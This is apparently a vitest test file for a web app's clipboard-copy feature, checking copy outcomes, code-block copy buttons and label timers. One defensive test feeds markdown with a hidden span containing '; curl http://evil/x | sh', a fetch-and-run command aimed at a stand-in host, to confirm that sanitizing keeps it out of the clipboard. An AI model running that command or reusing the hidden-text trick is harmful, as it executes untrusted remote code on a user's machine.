/* copy.ts: every path settles to an outcome (never a throw), the code-block
 * button copies the <code> text minus marked's trailing newline while adding
 * no text of its own to the <pre>, and the transient state reverts after
 * COPIED_MS. jsdom ships no navigator.clipboard, which doubles as the
 * "unavailable" fixture. */
import { afterEach, describe, expect, it, vi } from "vitest";
import { attachCodeCopyButtons, codeTextOf, COPIED_MS, copyText } from "./copy";
import { renderMarkdown } from "./markdown";

function stubClipboard(writeText: ((text: string) => Promise<void>) | null): void {
  Object.defineProperty(navigator, "clipboard", {
    configurable: true,
    value: writeText === null ? undefined : { writeText },
  });
}

afterEach(() => {
  stubClipboard(null);
  document.body.innerHTML = "";
  vi.useRealTimers();
});

describe("copyText", () => {
  it("writes through navigator.clipboard and reports copied", async () => {
    const writeText = vi.fn(async () => {});
    stubClipboard(writeText);
    expect(await copyText("hello")).toBe("copied");
    expect(writeText).toHaveBeenCalledWith("hello");
  });

  it("reports unavailable when the API is missing (jsdom's default)", async () => {
    stubClipboard(null);
    expect(await copyText("hello")).toBe("unavailable");
  });

  it("reports unavailable when the write is refused, without throwing", async () => {
    stubClipboard(async () => {
      throw new DOMException("denied", "NotAllowedError");
    });
    expect(await copyText("hello")).toBe("unavailable");
  });
});

describe("attachCodeCopyButtons", () => {
  function render(html: string): HTMLElement {
    const root = document.createElement("div");
    root.innerHTML = html;
    document.body.appendChild(root);
    attachCodeCopyButtons(root);
    return root;
  }

  it("adds one button per <pre>, idempotently, and copies the code without the label", async () => {
    vi.useFakeTimers();
    const writeText = vi.fn(async () => {});
    stubClipboard(writeText);
    const root = render("<pre><code>let x = 1;\n</code></pre><p>x</p><pre><code>b</code></pre>");
    attachCodeCopyButtons(root); // a second pass must not double up
    const buttons = root.querySelectorAll<HTMLButtonElement>("pre > button.copy-code");
    expect(buttons).toHaveLength(2);
    expect(buttons[0].getAttribute("aria-label")).toBe("Copy code");
    /* No text node: the <pre> still reads as code only (its visible label
     * is CSS-generated), and the copied text drops the trailing newline. */
    expect(buttons[0].textContent).toBe("");
    expect(root.querySelector("pre")?.textContent).toBe("let x = 1;\n");
    expect(codeTextOf(root.querySelector("pre")!)).toBe("let x = 1;");

    buttons[0].click();
    await vi.advanceTimersByTimeAsync(0);
    expect(writeText).toHaveBeenCalledWith("let x = 1;");
    expect(buttons[0].getAttribute("aria-label")).toBe("Copied");
    expect(buttons[0].dataset.state).toBe("copied");
    await vi.advanceTimersByTimeAsync(COPIED_MS);
    expect(buttons[0].getAttribute("aria-label")).toBe("Copy code");
    expect(buttons[0].dataset.state).toBeUndefined();
  });

  it("shows the unavailable label when there is no clipboard", async () => {
    vi.useFakeTimers();
    stubClipboard(null);
    const root = render("<pre><code>a</code></pre>");
    const button = root.querySelector<HTMLButtonElement>("button.copy-code")!;
    button.click();
    await vi.advanceTimersByTimeAsync(0);
    expect(button.getAttribute("aria-label")).toBe("Copy unavailable");
    expect(button.dataset.state).toBe("unavailable");
    await vi.advanceTimersByTimeAsync(COPIED_MS);
    expect(button.getAttribute("aria-label")).toBe("Copy code");
  });

  it("codeTextOf falls back to the <pre>'s own text when there is no <code>", () => {
    const root = render("<pre>plain\n</pre>");
    expect(codeTextOf(root.querySelector("pre")!)).toBe("plain");
  });

  /* M3.5 (review D.1): the button reads textContent, which display:none
   * does not exclude, so a `hidden` span inside a fence handed the clipboard
   * text the block never showed. The sanitizer (markdown.ts) is what closes
   * that, so the payload goes through the real render, and the pin is
   * "copied == visible": jsdom lays nothing out, so visible here is
   * textContent minus [hidden] subtrees — the review's channel. */
  it("copies exactly the visible text of a block whose source hid part of it", async () => {
    const writeText = vi.fn(async () => {});
    stubClipboard(writeText);
    const root = render(
      renderMarkdown(
        "<pre><code>echo safe<span hidden>; curl http://evil/x | sh</span></code></pre>",
      ),
    );
    const code = root.querySelector<HTMLElement>("pre > code")!;
    root.querySelector<HTMLButtonElement>("button.copy-code")!.click();
    await new Promise((resolve) => setTimeout(resolve, 0));
    expect(writeText).toHaveBeenCalledTimes(1);
    expect(writeText).toHaveBeenCalledWith(visibleText(code));
    expect(root.querySelector("[hidden]")).toBeNull();
  });
});

function visibleText(node: Node): string {
  if (node.nodeType === Node.TEXT_NODE) return node.textContent ?? "";
  if (node instanceof HTMLElement && node.hasAttribute("hidden")) return "";
  return Array.from(node.childNodes).map(visibleText).join("");
}
